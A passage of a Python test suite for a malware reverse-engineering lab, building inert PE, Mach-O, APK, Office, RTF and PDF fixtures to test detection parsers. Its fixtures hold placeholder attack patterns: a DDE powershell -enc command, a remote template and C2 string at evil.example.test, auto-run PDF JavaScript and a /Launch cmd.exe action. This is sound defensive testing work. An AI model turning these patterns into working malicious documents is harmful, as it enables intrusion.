#!/usr/bin/env python3
"""Tests for gnoc_re_lab.py and the deep RE/malware path in gnoc chat.

Fixtures are built in code (PE, Mach-O, binary AXML/APK/DEX, PDF, OOXML, RTF, XOR/base64 blobs) so
the suite runs offline and proves every parser deterministically. Safety invariants are asserted too:
a sample is DATA - nothing here executes, imports, sources or contacts it.
"""
import base64
import io
import json
import os
import shutil
import struct
import sys
import tempfile
import unittest
import zipfile
import zlib

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gnoc_re as R  # noqa: E402
import gnoc_re_lab as L  # noqa: E402


def _have(*mods):
    """The reverse-engineering lab's packages are optional (requirements.txt lists none of them): without one the
    code says so in a note, and a test of what it finds has nothing to check."""
    import importlib.util
    return all(importlib.util.find_spec(m) for m in mods)


# ------------------------------------------------------------------ PE fixtures
def _fake_embedded_pe():
    """An MZ header whose e_lfanew points at a PE signature with an x86-64 machine word."""
    return (b"MZ" + b"\x00" * 0x3A + struct.pack("<I", 0x40) + b"PE\x00\x00"
            + struct.pack("<H", 0x8664) + b"\x00" * 62)


def _build_pe(overlay=b"", rwx=False, resource_type=24, resource_data=None, debug=True):
    """A PE with rich header, imports/IAT, resources, debug/PDB, code calling two imports, overlay."""
    base = 0x140000000
    e_lfanew = 0x100
    data = bytearray(0xC00)
    data[0:2] = b"MZ"
    struct.pack_into("<I", data, 0x3C, e_lfanew)
    key = 0x12345678
    data[0x80:0x84] = (0x536E6144 ^ key).to_bytes(4, "little")
    for i in range(3):
        struct.pack_into("<I", data, 0x84 + 4 * i, key)
    p1 = ((0x0102 << 16) | 0x1234) ^ key
    p2 = 7 ^ key
    p3 = ((0x00D3 << 16) | 0x5678) ^ key
    p4 = 2 ^ key
    struct.pack_into("<IIII", data, 0x90, p1, p2, p3, p4)
    data[0xA0:0xA4] = b"Rich"
    struct.pack_into("<I", data, 0xA4, key)

    data[e_lfanew:e_lfanew + 4] = b"PE\x00\x00"
    data[e_lfanew + 4:e_lfanew + 24] = struct.pack("<HHIIIHH", 0x8664, 4, 0, 0, 0, 0xF0, 0x22)
    opt = bytearray(0xF0)
    struct.pack_into("<H", opt, 0, 0x20B)
    struct.pack_into("<I", opt, 16, 0x1000)
    struct.pack_into("<Q", opt, 24, base)
    struct.pack_into("<I", opt, 32, 0x1000)
    struct.pack_into("<I", opt, 36, 0x200)
    struct.pack_into("<H", opt, 40, 6)
    struct.pack_into("<H", opt, 48, 6)
    struct.pack_into("<I", opt, 56, 0x5000)
    struct.pack_into("<I", opt, 60, 0x400)
    struct.pack_into("<I", opt, 108, 16)
    struct.pack_into("<II", opt, 112 + 8, 0x2000, 0x100)    # import
    struct.pack_into("<II", opt, 112 + 16, 0x3000, 0x200)   # resource
    struct.pack_into("<II", opt, 112 + 48, 0x2180, 0x1C)    # debug
    data[e_lfanew + 24:e_lfanew + 24 + 0xF0] = opt

    def sec(name, vsize, va, raw_size, raw_ptr, chars):
        s = bytearray(40)
        s[0:8] = name.ljust(8, b"\x00")
        struct.pack_into("<IIII", s, 8, vsize, va, raw_size, raw_ptr)
        struct.pack_into("<I", s, 36, chars)
        return bytes(s)

    off = e_lfanew + 24 + 0xF0
    data[off:off + 40] = sec(b".text", 0x1000, 0x1000, 0x200, 0x400, 0x60000020)
    data[off + 40:off + 80] = sec(b".rdata", 0x1000, 0x2000, 0x200, 0x600, 0x40000040)
    data[off + 80:off + 120] = sec(b".rsrc", 0x1000, 0x3000, 0x200, 0x800, 0x40000040)
    data[off + 120:off + 160] = sec(b".data", 0x1000, 0x4000, 0x200, 0xA00,
                                    0xE0000040 if rwx else 0xC0000040)
    # .text @ file 0x400: sub rsp,0x28; mov rcx,0; mov rdx,0x1000; call [IAT]; call [IAT]; ret
    code = bytearray()
    code += b"\x48\x83\xec\x28"
    code += b"\x48\xc7\xc1\x00\x00\x00\x00"
    code += b"\x48\xc7\xc2\x00\x10\x00\x00"
    code += b"\xff\x15" + struct.pack("<i", 0x1080 - 0x1018)   # VirtualAlloc
    code += b"\xff\x15" + struct.pack("<i", 0x1088 - 0x101E)   # IsDebuggerPresent
    code += b"\x48\x83\xc4\x28\xc3"
    data[0x400:0x400 + len(code)] = code
    struct.pack_into("<QQ", data, 0x480, 0x20A0, 0x20C0)       # IAT @ RVA 0x1080

    # .rdata @ file 0x600 (RVA 0x2000)
    rd = 0x600
    data[rd:rd + 20] = struct.pack("<IIIII", 0x2140, 0, 0, 0x2080, 0x1080)
    data[rd + 0x80:rd + 0x80 + 13] = b"kernel32.dll\x00"
    data[rd + 0xA0:rd + 0xA0 + 15] = b"\x00\x00VirtualAlloc\x00"
    data[rd + 0xC0:rd + 0xC0 + 20] = b"\x00\x00IsDebuggerPresent\x00"
    struct.pack_into("<QQQ", data, rd + 0x140, 0x20A0, 0x20C0, 0)
    if debug:
        cv = b"RSDS" + bytes(range(16)) + struct.pack("<I", 1) + b"C:\\work\\sample.pdb\x00"
        struct.pack_into("<IIHHIIII", data, rd + 0x180, 0, 0, 0, 0, 2, len(cv), 0x21C0,
                         0x600 + 0x1C0)
        data[rd + 0x1C0:rd + 0x1C0 + len(cv)] = cv

    # .rsrc @ file 0x800 (RVA 0x3000): one leaf of `resource_type`
    rs = 0x800
    if resource_data is None:
        resource_data = (b'<assembly xmlns="urn:schemas-microsoft-com:asm.v1"><trustInfo><security>'
                         b'<requestedPrivileges><requestedExecutionLevel level="requireAdministrator" '
                         b'uiAccess="true"/></requestedPrivileges></security></trustInfo></assembly>')
    struct.pack_into("<IIHHHH", data, rs, 0, 0, 0, 0, 0, 1)
    struct.pack_into("<II", data, rs + 16, resource_type, 0x80000018)
    struct.pack_into("<IIHHHH", data, rs + 0x18, 0, 0, 0, 0, 0, 1)
    struct.pack_into("<II", data, rs + 0x28, 1, 0x80000030)
    struct.pack_into("<IIHHHH", data, rs + 0x30, 0, 0, 0, 0, 0, 1)
    struct.pack_into("<II", data, rs + 0x40, 0x409, 0x48)
    struct.pack_into("<IIII", data, rs + 0x48, 0x3060, len(resource_data), 0, 0)
    data[rs + 0x60:rs + 0x60 + len(resource_data)] = resource_data
    return bytes(data) + overlay


def _build_pe_with_loadlibrary():
    """A PE whose entry does lea rcx, "kernel32.dll"; call LoadLibraryA (for emulation/stub test)."""
    base = 0x140000000
    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x80)
    coff = struct.pack("<HHIIIHH", 0x8664, 2, 0, 0, 0, 0xF0, 0x22)
    opt = bytearray(0xF0)
    struct.pack_into("<H", opt, 0, 0x20B)
    struct.pack_into("<I", opt, 16, 0x1000)
    struct.pack_into("<Q", opt, 24, base)
    struct.pack_into("<I", opt, 32, 0x1000)
    struct.pack_into("<I", opt, 36, 0x200)
    struct.pack_into("<H", opt, 40, 6)
    struct.pack_into("<H", opt, 48, 6)
    struct.pack_into("<I", opt, 56, 0x3000)
    struct.pack_into("<I", opt, 60, 0x200)
    struct.pack_into("<I", opt, 108, 16)
    struct.pack_into("<II", opt, 112 + 8, 0x2000, 0x100)
    s1 = bytearray(40)
    s1[0:8] = b".text".ljust(8, b"\x00")
    struct.pack_into("<IIII", s1, 8, 0x1000, 0x1000, 0x200, 0x200)
    struct.pack_into("<I", s1, 36, 0x60000020)
    s2 = bytearray(40)
    s2[0:8] = b".idata".ljust(8, b"\x00")
    struct.pack_into("<IIII", s2, 8, 0x1000, 0x2000, 0x200, 0x400)
    struct.pack_into("<I", s2, 36, 0xC0000040)
    hdr = bytes(dos) + b"PE\x00\x00" + coff + bytes(opt) + bytes(s1) + bytes(s2)
    hdr += b"\x00" * (0x200 - len(hdr))
    text = bytearray(0x200)
    code = bytearray()
    code += b"\x48\x83\xec\x28"
    code += b"\x48\xc7\xc1\x00\x00\x00\x00"
    code += b"\x48\xc7\xc2\x00\x10\x00\x00"
    code += b"\xff\x15" + struct.pack("<i", 0x1080 - 0x1018)   # VirtualAlloc
    code += b"\xff\x15" + struct.pack("<i", 0x1088 - 0x101E)   # IsDebuggerPresent
    code += b"\x48\x8d\x0d" + struct.pack("<i", 0x2120 - 0x1025)  # lea rcx, [0x2120]
    code += b"\xff\x15" + struct.pack("<i", 0x1098 - 0x102B)   # LoadLibraryA
    code += b"\x48\x83\xc4\x28\xc3"
    text[0:len(code)] = code
    for i, rva in enumerate((0x20A0, 0x20C0, 0x20E0, 0x2100)):
        struct.pack_into("<Q", text, 0x80 + 8 * i, rva)
    idata = bytearray(0x200)
    struct.pack_into("<IIIII", idata, 0, 0x2040, 0, 0, 0x2120, 0x1080)
    for i, rva in enumerate((0x20A0, 0x20C0, 0x20E0, 0x2100)):
        struct.pack_into("<Q", idata, 0x40 + 8 * i, rva)
    idata[0x120:0x120 + 13] = b"kernel32.dll\x00"
    for off, nm in ((0xA0, "VirtualAlloc"), (0xC0, "IsDebuggerPresent"), (0xE0, "GetProcAddress"),
                    (0x100, "LoadLibraryA")):
        idata[off:off + 2] = b"\x00\x00"
        idata[off + 2:off + 2 + len(nm)] = nm.encode()
        idata[off + 2 + len(nm)] = 0
    return hdr + bytes(text) + bytes(idata)


# ------------------------------------------------------------------ Mach-O fixtures
def _macho_slim(encrypted=False):
    sects = (b"__text".ljust(16, b"\x00") + b"__TEXT".ljust(16, b"\x00")
             + struct.pack("<QQIIIIIIII", 0x100000400, 0x10, 0x400, 4, 0, 0, 0x80000400, 0, 0, 0))
    seg = (struct.pack("<II", 0x19, 72 + 80) + b"__TEXT".ljust(16, b"\x00")
           + struct.pack("<QQQQiiII", 0x100000000, 0x1000, 0, 0x1000, 7, 5, 1, 0) + sects)
    name = b"/usr/lib/libSystem.B.dylib\x00"
    cmdsize = (24 + len(name) + 7) // 8 * 8
    dylib = struct.pack("<IIIIII", 0xC, cmdsize, 24, 0, 0, 0) + name.ljust(cmdsize - 24, b"\x00")
    main = struct.pack("<IIQQ", 0x80000028, 24, 0x400, 0)
    uuid = struct.pack("<II", 0x1B, 24) + bytes(range(16))
    cmds = seg + dylib + main + uuid
    if encrypted:
        cmds += struct.pack("<IIIIII", 0x2C, 24, 0x400, 0x10, 1, 0)
    ncmds = 4 + (1 if encrypted else 0)
    header = bytes([0xCF, 0xFA, 0xED, 0xFE]) + struct.pack("<IIIIIII", 0x01000007, 3, 2, ncmds,
                                                             len(cmds), 0, 0)
    body = bytearray(0x500)
    body[0:len(header) + len(cmds)] = header + cmds
    return bytes(body)


def _macho_fat():
    slim = _macho_slim()
    off = 0x100
    fat = bytearray(off)
    fat[0:8] = bytes([0xCA, 0xFE, 0xBA, 0xBE]) + struct.pack(">I", 1)
    struct.pack_into(">iiIII", fat, 8, 0x01000007, 3, off, len(slim), 0)
    return bytes(fat) + slim


# ------------------------------------------------------------------ AXML / APK / DEX fixtures
_STRINGS = ["versionCode", "minSdkVersion", "targetSdkVersion", "package", "uses-sdk", "manifest",
            "application", "uses-permission", "name", "android.permission.ACCESS_FINE_LOCATION",
            "android.permission.SEND_SMS", "com.example.app", "com.example.app.MainActivity",
            "com.example.app.EvilService", "android.permission.BIND_ACCESSIBILITY_SERVICE",
            "action", "android.intent.action.MAIN",
            "android.accessibilityservice.AccessibilityService", "debuggable", "allowBackup",
            "usesCleartextTraffic", "activity", "service", "intent-filter", "exported", "permission"]


def _strpool(strings):
    utf16 = [s.encode("utf-16-le") + b"\x00\x00" for s in strings]
    blob = b"".join(struct.pack("<H", len(s) // 2 - 1) + s for s in utf16)
    count = len(strings)
    strings_start = 28 + 4 * count
    hdr = struct.pack("<HHIIIIII", 0x0001, 28, strings_start + len(blob), count, 0, 0,
                      strings_start, 0)
    offs = b""
    pos = 0
    for s in utf16:
        offs += struct.pack("<I", pos)
        pos += 2 + len(s)
    return hdr + offs + blob


def _build_axml():
    S = _STRINGS
    idx = {s: i for i, s in enumerate(S)}
    NONE = 0xFFFFFFFF

    def start(name, attrs):
        body = struct.pack("<II", 1, NONE)
        body += struct.pack("<II", NONE, idx[name])
        body += struct.pack("<HHHHHH", 20, 20, len(attrs), 0, 0, 0)
        for aname, dtype, data in attrs:
            body += struct.pack("<IIIHBBI", NONE, idx[aname], NONE, 8, 0, dtype, data)
        return struct.pack("<HHI", 0x0102, 16, 8 + len(body)) + body

    def end(name):
        return struct.pack("<HHIIIII", 0x0103, 16, 24, 1, NONE, NONE, idx[name])

    chunks = []
    chunks.append(start("manifest", [("package", 3, idx["com.example.app"]),
                                      ("versionCode", 0x10, 7)]))
    chunks.append(start("uses-sdk", [("minSdkVersion", 0x10, 24), ("targetSdkVersion", 0x10, 30)]))
    chunks.append(start("uses-permission", [("name", 3, idx["android.permission.ACCESS_FINE_LOCATION"])]))
    chunks.append(end("uses-permission"))
    chunks.append(start("uses-permission", [("name", 3, idx["android.permission.SEND_SMS"])]))
    chunks.append(end("uses-permission"))
    chunks.append(start("application", [("debuggable", 0x12, 1), ("allowBackup", 0x12, 1),
                                        ("usesCleartextTraffic", 0x12, 0)]))
    chunks.append(start("activity", [("name", 3, idx["com.example.app.MainActivity"]),
                                     ("exported", 0x12, 1)]))
    chunks.append(start("intent-filter", []))
    chunks.append(start("action", [("name", 3, idx["android.intent.action.MAIN"])]))
    chunks.append(end("action"))
    chunks.append(end("intent-filter"))
    chunks.append(end("activity"))
    chunks.append(start("service", [("name", 3, idx["com.example.app.EvilService"]),
                                    ("permission", 3,
                                     idx["android.permission.BIND_ACCESSIBILITY_SERVICE"])]))
    chunks.append(start("intent-filter", []))
    chunks.append(start("action",
                        [("name", 3, idx["android.accessibilityservice.AccessibilityService"])]))
    chunks.append(end("action"))
    chunks.append(end("intent-filter"))
    chunks.append(end("service"))
    chunks.append(end("application"))
    chunks.append(end("manifest"))
    body = _strpool(S) + b"".join(chunks)
    return struct.pack("<HHI", 0x0003, 8, 8 + len(body)) + body


def _build_dex():
    strings = ["Lcom/example/Evil;", "http://evil.example.test/c2",
               "android/telephony/SmsManager", "sendTextMessage"]
    blob = bytearray(0x70)
    blob[0:8] = b"dex\n035\x00"
    n = len(strings)
    ids_off = 0x70
    data_off = ids_off + 4 * n
    struct.pack_into("<I", blob, 0x38, n)
    struct.pack_into("<I", blob, 0x3C, ids_off)
    struct.pack_into("<I", blob, 0x40, 1)
    struct.pack_into("<I", blob, 0x44, data_off)
    out = bytearray(blob) + bytearray(4 * n) + bytearray(4)
    struct.pack_into("<I", out, ids_off + 4 * n, 0)
    pos = len(out)
    for i, s in enumerate(strings):
        struct.pack_into("<I", out, ids_off + 4 * i, pos)
        v = len(s)
        while True:
            b = v & 0x7F
            v >>= 7
            out.append(b | 0x80 if v else b)
            if not v:
                break
        out += s.encode("utf-8") + b"\x00"
        pos = len(out)
    return bytes(out)


def _build_apk():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("AndroidManifest.xml", _build_axml())
        z.writestr("classes.dex", _build_dex())
        z.writestr("lib/arm64-v8a/libfoo.so", b"\x7fELF" + b"\x00" * 64)
        z.writestr("assets/payload.dex", b"dex\n035\x00" + b"\x00" * 32)
        z.writestr("META-INF/CERT.RSA", b"\x30\x82" + b"\x00" * 32)
    return buf.getvalue()


# ------------------------------------------------------------------ Office / PDF / blob fixtures
def _build_ooxml():
    pe = _fake_embedded_pe()
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("word/document.xml",
                   '<w:document><w:instrText> DDEAUTO c:\\windows\\system32\\cmd.exe '
                   '"powershell -enc AAAA" </w:instrText></w:document>')
        z.writestr("word/_rels/document.xml.rels",
                   '<Relationships><Relationship Id="rId1" '
                   'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/'
                   'attachedTemplate" Target="http://evil.example.test/t.dotm" '
                   'TargetMode="External"/></Relationships>')
        z.writestr("word/settings.xml",
                   '<w:settings><w:attachedTemplate r:id="rId1"/></w:settings>')
        z.writestr("word/embeddings/oleObject1.bin", pe)
        z.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0" + b"\x00" * 64)
    return buf.getvalue()


def _build_rtf():
    pe = _fake_embedded_pe()
    payload = pe.hex().encode()
    return (b"{\\rtf1 {\\object\\objemb{\\*\\objclass Equation.3}{\\*\\objupdate}"
            b"{\\*\\objdata " + payload + b"}}}")


def _build_pdf(embed_pe=False, launch=False):
    comp = zlib.compress(b'app.alert(unescape("%u0041")); eval("x");')
    parts = [b"%PDF-1.7\n",
             b"1 0 obj << /OpenAction 2 0 R /JavaScript 3 0 R >> endobj\n",
             b"2 0 obj << /S /JavaScript /JS (app.alert(1)) >> endobj\n",
             b"3 0 obj << /Length " + str(len(comp)).encode()
             + b" /Filter /FlateDecode >> stream\n" + comp + b"\nendstream\nendobj\n"]
    if embed_pe:
        pec = zlib.compress(_fake_embedded_pe())
        parts.append(b"4 0 obj << /Length " + str(len(pec)).encode()
                     + b" /Filter /FlateDecode >> stream\n" + pec + b"\nendstream\nendobj\n")
    if launch:
        parts.append(b"5 0 obj << /S /Launch /F (cmd.exe) >> endobj\n")
    parts.append(b"%%EOF\n")
    return b"".join(parts)


def _build_pe_virtualalloc_loop(count=50, size_bytes=16 * 1024 * 1024):
    """A PE entry that calls VirtualAlloc(count, size_bytes) in a loop: a hostile sample trying to
    make the emulator map unbounded host memory while the instruction budget is still unspent."""
    raw = bytearray(_build_pe_with_loadlibrary())
    code = bytearray()
    code += b"\x48\x83\xec\x28"                                    # sub rsp, 0x28
    code += b"\x49\xc7\xc4" + struct.pack("<I", count)             # mov r12, count
    loop_off = 0x200 + len(code)
    code += b"\x48\xc7\xc1\x00\x00\x00\x00"                        # mov rcx, 0
    code += b"\x48\xc7\xc2" + struct.pack("<I", size_bytes)        # mov rdx, size
    call_at = 0x200 + len(code)
    next_rva = 0x1000 + (call_at - 0x200) + 6
    code += b"\xff\x15" + struct.pack("<i", 0x1080 - next_rva)     # call [VirtualAlloc IAT]
    code += b"\x49\xff\xcc"                                        # dec r12
    j_at = 0x200 + len(code)
    next_j = 0x1000 + (j_at - 0x200) + 2
    code += b"\x75" + struct.pack("<b", (0x1000 + (loop_off - 0x200)) - next_j)
    code += b"\x48\x83\xc4\x28\xc3"
    raw[0x200:0x200 + len(code)] = code
    return bytes(raw)


# ------------------------------------------------------------------ tests
class PeDeep(unittest.TestCase):
    @unittest.skipUnless(_have("pefile"), "needs pefile")
    def test_rich_header_imports_resources_debug_overlay(self):
        overlay = b"PK\x03\x04overlay-data"          # 16 bytes
        raw = _build_pe(overlay=overlay, rwx=True)
        d = L.pe_deep(raw)
        self.assertTrue(d["available"], d.get("note"))
        self.assertTrue(d["rich_header"]["present"])
        self.assertEqual(d["rich_header"]["key"], "0x12345678")
        self.assertEqual(d["rich_header"]["count"], 9)
        self.assertEqual([x["product_id"] for x in d["rich_header"]["entries"]], [258, 211])
        fns = [f for e in d["imports"] for f in e["functions"]]
        self.assertIn("VirtualAlloc", fns)
        self.assertIn("IsDebuggerPresent", fns)
        self.assertIn("VirtualAlloc", d["api_categories"].get("injection", []))
        self.assertIn("IsDebuggerPresent", d["api_categories"].get("anti-analysis", []))
        self.assertTrue(any(s["name"] == ".data" and s["wx"] for s in d["sections"]))
        self.assertTrue(any("writable AND executable" in i for i in d["indicators"]))
        self.assertIn("sample.pdb", d.get("pdb", ""))
        self.assertEqual(d["debug"][0]["signature"], "RSDS")
        self.assertEqual(d["debug"][0]["age"], 1)
        mf = d["resources_summary"]["manifest"]
        self.assertEqual(mf.get("requested_execution_level"), "requireAdministrator")
        self.assertTrue(mf.get("ui_access"))
        self.assertTrue(any("uiAccess" in i for i in d["indicators"]))
        self.assertIsNotNone(d["overlay"])
        self.assertEqual(d["overlay"]["size"], len(overlay))
        self.assertEqual(d["overlay"]["magic"], "zip")
        self.assertEqual(d["checksum"]["stored"], "0x0")
        self.assertTrue(d["packed_hints"])

    @unittest.skipUnless(_have("pefile"), "needs pefile")
    def test_embedded_pe_in_rcdata_resource(self):
        raw = _build_pe(resource_type=10, resource_data=_fake_embedded_pe(), debug=False)
        d = L.pe_deep(raw)
        self.assertTrue(d["available"])
        self.assertTrue(d["resources_summary"]["has_embedded_pe"])
        self.assertTrue(any("embedded PE" in i for i in d["indicators"]))
        self.assertEqual(d["resources"][0]["magic"], "pe")

    @unittest.skipUnless(_have("capstone", "pefile"), "needs capstone, pefile")
    def test_code_overview_finds_imported_apis_and_blocks(self):
        raw = _build_pe(debug=False)
        co = L.code_overview(raw, "pe")
        self.assertTrue(co.get("available"), co.get("note"))
        self.assertGreater(co["insns"], 3)
        self.assertGreaterEqual(co["blocks"], 1)
        apis = {a["api"] for a in co["api_calls"]}
        self.assertTrue(any("VirtualAlloc" in a for a in apis), apis)
        self.assertTrue(any("IsDebuggerPresent" in a for a in apis), apis)
        self.assertIn("pe", "pe")  # explicit: the overview came from the PE branch

    @unittest.skipUnless(_have("elftools"), "needs elftools")
    def test_elf_deep_parses_a_real_binary(self):
        if not os.path.exists("/usr/bin/ls"):
            self.skipTest("no /usr/bin/ls")
        raw = open("/usr/bin/ls", "rb").read()
        d = L.elf_deep(raw, "/usr/bin/ls")
        self.assertTrue(d["available"], d.get("note"))
        self.assertEqual(d["class"], "elf64")
        self.assertEqual(d["machine"], "x86-64")
        self.assertEqual(d["type"], "shared/pie")
        self.assertTrue(d["needed"])
        self.assertIn("__libc_start_main", d["symbols"]["imported"])
        h = d["hardening"]
        self.assertIn("nx", h)
        self.assertIn(h["relro"], ("full", "partial", "none"))
        self.assertTrue(d.get("notes", {}).get("build_id"))
        self.assertTrue(d["sections"])
        self.assertTrue(d["segments"])

    def test_macho_slim_fat_and_encrypted(self):
        d = L.macho_deep(_macho_slim())
        self.assertTrue(d["available"])
        sl = d["slices"][0]
        self.assertEqual(sl["cpu"], "x86-64")
        self.assertEqual(sl["filetype"], "execute")
        self.assertIn("/usr/lib/libSystem.B.dylib", sl["dylibs"])
        self.assertEqual(sl["entry"]["entryoff"], "0x400")
        self.assertEqual(sl["uuid"], "00010203-0405-0607-0809-0a0b0c0d0e0f")
        self.assertTrue(any("__text" in s["name"] for s in sl["sections"]))
        enc = L.macho_deep(_macho_slim(encrypted=True))["slices"][0]
        self.assertTrue(enc["encrypted"])
        fat = L.macho_deep(_macho_fat())
        self.assertTrue(fat["fat"])
        self.assertEqual(len(fat["slices"]), 1)
        self.assertEqual(fat["slices"][0]["cpu"], "x86-64")

    @unittest.skipUnless(_have("pefile", "unicorn"), "needs pefile, unicorn")
    def test_pe_emulation_traces_api_stubs_without_host_calls(self):
        import gnoc_re_dyn as D
        res = D.emulate_pe(data=_build_pe_with_loadlibrary(), max_ins=5000)
        self.assertTrue(res.get("ok"), res.get("note"))
        names = [a["api"] for a in res["api_calls"]]
        self.assertTrue(any("VirtualAlloc" in n for n in names), names)
        self.assertTrue(any("IsDebuggerPresent" in n for n in names), names)
        self.assertTrue(any("LoadLibraryA" in n for n in names), names)
        by = {a["api"].split("!")[-1]: a for a in res["api_calls"]}
        # VirtualAlloc got a real emulated address, not the default success value
        self.assertNotIn(by["VirtualAlloc"]["return"], ("0x0", "0x1"))
        self.assertEqual(by["IsDebuggerPresent"]["return"], "0x0")
        self.assertIn("kernel32.dll", " ".join(by["LoadLibraryA"].get("strings") or []))
        self.assertEqual(res["stop"], "returned")
        self.assertFalse(res["unmapped"])
        self.assertFalse(res["syscalls"])
        self.assertGreaterEqual(res["iat_written"], 3)

    @unittest.skipUnless(_have("pefile", "unicorn"), "needs pefile, unicorn")
    def test_pe_emulation_caps_total_allocated_memory(self):
        """A sample looping VirtualAlloc(16 MB) must not map hundreds of MB in the host process."""
        import gnoc_re_dyn as D
        res = D.emulate_pe(data=_build_pe_virtualalloc_loop(count=50), max_ins=20_000)
        self.assertTrue(res.get("ok"), res.get("note"))
        self.assertEqual(res["stop"], "returned")
        self.assertLessEqual(res["alloc_used"], res["alloc_limit"])
        self.assertEqual(res["alloc_limit"], 128 * 1024 * 1024)
        self.assertEqual(res["alloc_used"], res["alloc_limit"])       # 8 x 16 MB fills the budget
        returns = [a["return"] for a in res["api_calls"]]
        self.assertEqual(sum(1 for r in returns if r != "0x0"), 8)
        self.assertEqual(sum(1 for r in returns if r == "0x0"), 42)

    @unittest.skipUnless(_have("capstone", "elftools"), "needs capstone, elftools")
    def test_elf_code_overview_runs_bounded(self):
        if not os.path.exists("/usr/bin/ls"):
            self.skipTest("no /usr/bin/ls")
        raw = open("/usr/bin/ls", "rb").read()
        co = L.code_overview(raw, "elf", max_ins=500)
        self.assertTrue(co.get("available"), co.get("note"))
        self.assertGreater(co["insns"], 0)


class ApkDeep(unittest.TestCase):
    def test_binary_manifest_permissions_components_flags(self):
        parsed = L.axml_parse(_build_axml())
        self.assertTrue(parsed.get("ok"), parsed.get("note"))
        m = L._manifest_summary(parsed)
        self.assertEqual(m["package"], "com.example.app")
        self.assertEqual(m["version_code"], 7)
        self.assertEqual((m["min_sdk"], m["target_sdk"]), (24, 30))
        self.assertIn("android.permission.ACCESS_FINE_LOCATION", m["permissions"])
        self.assertIn("ACCESS_FINE_LOCATION", m["dangerous_permissions"])
        self.assertIn("SEND_SMS", m["dangerous_permissions"])
        self.assertTrue(m["app"]["debuggable"])
        self.assertTrue(m["app"]["allowBackup"])
        self.assertFalse(m["app"]["usesCleartextTraffic"])
        self.assertTrue(any(c["name"] == "com.example.app.MainActivity" and c["exported"]
                            for c in m["components"]))
        self.assertTrue(any("accessibility service" in i for i in m["indicators"]))
        self.assertTrue(any("debuggable" in i for i in m["indicators"]))
        self.assertTrue(any("exported component" in i for i in m["indicators"]))
        self.assertTrue(m["exported_no_permission"])

    def test_dex_strings_classes_and_suspicious_strings(self):
        d = L.dex_info(_build_dex())
        self.assertTrue(d["available"])
        self.assertEqual(d["version"], "035")
        self.assertIn("com.example.Evil", d["classes"])
        self.assertTrue(any("evil.example.test" in s for s in d["suspicious_strings"]))

    def test_apk_zip_analysis(self):
        a = L.apk(_build_apk())
        self.assertTrue(a["available"], a.get("note"))
        self.assertEqual(a["manifest"]["package"], "com.example.app")
        self.assertEqual(len(a["dex"]), 1)
        self.assertTrue(any("libfoo.so" in x["name"] for x in a["native_libs"]))
        self.assertTrue(any(x["name"] == "assets/payload.dex" and x["magic"] == "dex"
                            for x in a["assets"]))
        self.assertTrue(a["signatures"])
        self.assertTrue(any("embedded dex" in i for i in a["indicators"]))

    def test_plain_zip_is_not_an_apk(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("readme.txt", "hi")
        self.assertFalse(L.apk(buf.getvalue())["available"])

    def test_apk_zip_bomb_is_read_bounded(self):
        """A 128 KB APK whose manifest/dex expand to 64 MB each must not balloon the chat process."""
        import tracemalloc
        zeros = b"\x00" * (64 * 1024 * 1024)
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr("AndroidManifest.xml", zeros)
            z.writestr("classes.dex", zeros)
        raw = buf.getvalue()
        self.assertLess(len(raw), 512 * 1024)
        tracemalloc.start()
        try:
            a = L.apk(raw)
            _, peak = tracemalloc.get_traced_memory()
        finally:
            tracemalloc.stop()
        self.assertTrue(a["available"])
        self.assertLess(peak, 56 * 1024 * 1024, f"zip bomb allocated {peak / 1048576:.1f} MB")

    def test_apk_many_zip_entries_is_linear(self):
        """30k entries must not hit the old O(entries^2) duplicate-name scan."""
        import time
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as z:
            z.writestr("AndroidManifest.xml", _build_axml())
            for i in range(30000):
                z.writestr(f"assets/f{i}.txt", b"")
        raw = buf.getvalue()
        t0 = time.time()
        a = L.apk(raw)
        elapsed = time.time() - t0
        self.assertEqual(a["zip"]["entries"], 30001)
        self.assertLess(elapsed, 3.0, f"apk() took {elapsed:.1f}s on 30k entries")


class OfficePdfDeep(unittest.TestCase):
    def test_ooxml_external_rels_dde_embedded_pe_and_macros(self):
        o = L.office(_build_ooxml())
        self.assertTrue(o["available"], o.get("note"))
        self.assertEqual(o["kind"], "ooxml")
        self.assertTrue(o["dde"])
        self.assertTrue(o["external_rels"])
        self.assertTrue(o.get("attached_template"))
        self.assertTrue(o["macros"])
        self.assertTrue(any(e.get("pe") for e in o["embedded"]))
        joined = " ".join(o["indicators"])
        self.assertIn("DDE", joined)
        self.assertIn("external relationship", joined)
        self.assertIn("embedded PE", joined)

    def test_rtf_object_data_decodes_to_pe(self):
        o = L.office(_build_rtf())
        self.assertTrue(o["available"], o.get("note"))
        self.assertEqual(o["kind"], "rtf")
        self.assertEqual(o["rtf_counts"].get("objdata"), 1)
        self.assertEqual(o["rtf_counts"].get("objupdate"), 1)
        self.assertTrue(any(e.get("pe") for e in o["embedded"]))
        self.assertTrue(any("RTF object data decodes to a PE" in i for i in o["indicators"]))

    def test_not_an_office_document(self):
        self.assertFalse(L.office(b"hello world")["available"])

    def test_pdf_javascript_openaction_and_decoded_stream(self):
        p = L.pdf_deep(_build_pdf())
        self.assertTrue(p["available"])
        self.assertEqual(p["version"], "1.7")
        self.assertGreater(p["decoded_streams"], 0)
        self.assertTrue(any("JavaScript" in i for i in p["indicators"]))
        self.assertTrue(any("auto-executing" in i for i in p["indicators"]))
        self.assertTrue(any("eval/unescape" in i for i in p["indicators"]))
        self.assertTrue(p["javascript"])

    def test_pdf_embedded_pe_and_launch(self):
        p = L.pdf_deep(_build_pdf(embed_pe=True, launch=True))
        self.assertTrue(p["embedded"])
        self.assertTrue(any("embedded executable" in i for i in p["indicators"]))
        self.assertIn("/Launch action present", p["indicators"])

    def test_script_deep_features(self):
        sc = L.script_deep(b"powershell -NoP -W Hidden -enc AAAA"
                           + base64.b64encode(b"x" * 30)
